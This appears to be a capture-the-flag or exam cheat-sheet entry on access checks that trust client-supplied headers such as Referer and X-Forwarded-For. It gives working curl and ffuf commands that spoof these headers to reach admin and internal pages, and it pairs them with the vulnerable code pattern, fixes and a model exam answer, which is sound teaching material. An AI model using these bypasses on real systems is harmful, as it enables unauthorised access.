# Trusting client headers (Referer, X-Forwarded-For, User-Agent…) (CWE-293, CWE-290)

**Signs**: "staff only", "internal only", "you must come from…", "only from the office/localhost",
"only our app"; 403 without asking you to log in; hint "who sent you this way?".

## Referer gate
The page checks that `Referer` contains some path. Find the expected path (a "staff home" link, a
path *mentioned* in page text) and forge it:
```bash
curl -s -H "Referer: $T/wiki/staff-home" $T/wiki/internal/ops-runbook | grep -o 'flag{[^}]*}'
```

## IP allow-list via proxy headers
```bash
for h in X-Forwarded-For X-Real-IP X-Client-IP X-Originating-IP X-Remote-IP X-Remote-Addr \
         True-Client-IP CF-Connecting-IP Forwarded; do
  echo "$h: $(curl -s -o /dev/null -w '%{http_code}' -H "$h: 127.0.0.1" $T/admin)"; done
# Forwarded syntax:  -H 'Forwarded: for=127.0.0.1'
```
Values: `127.0.0.1`, `localhost`, `::1`, `10.0.0.1`, `192.168.0.1`, the server's own IP.

## Other headers
| Header | Try |
|---|---|
| `User-Agent` | `Googlebot`, the "official app" UA, `admin` |
| `Origin` | the site's own origin (CORS-based checks) |
| `Host` | `localhost`, internal names (may also change password-reset link host) |
| `X-Original-URL` / `X-Rewrite-URL` | `/admin` (proxy path override → 403 bypass) |
| `X-HTTP-Method-Override` | `PUT`/`DELETE` |

Fuzz all at once: `ffuf -u $T/admin -H 'FUZZ: 127.0.0.1' -w wordlists/web/ip-headers.txt -mc 200`.

Seen in: `auth2` (Harbor Wiki: `/wiki/internal/ops-runbook` only checks `Referer` contains
`/wiki/staff-home`; path appears in page text, not as a link).

## Why it happens
Access is decided by **request headers the client controls**: `Referer` ("came from the staff page"),
`X-Forwarded-For`/`X-Real-IP` ("from localhost"), `User-Agent` ("our app"). They're just text the
client sends; any value can be forged with curl.
```python
if "/wiki/staff-home" in request.headers.get("Referer", ""): return runbook()
if request.headers.get("X-Forwarded-For") == "127.0.0.1": return admin()
```

## Fix
- Authenticate users (session) and authorize by role; never by Referer/User-Agent.
- Only trust `X-Forwarded-For` set by **your own** proxy (configure trusted proxies, e.g. Werkzeug
  `ProxyFix(x_for=1)` behind exactly one proxy) and strip client-supplied copies.

**Explain it (exam)**: "Authentication bypass by spoofing (CWE-290/CWE-293): the internal page only
checks that the Referer contains `/wiki/staff-home`; sending that header grants access. Fix: real
authentication/authorization; headers are attacker-controlled."
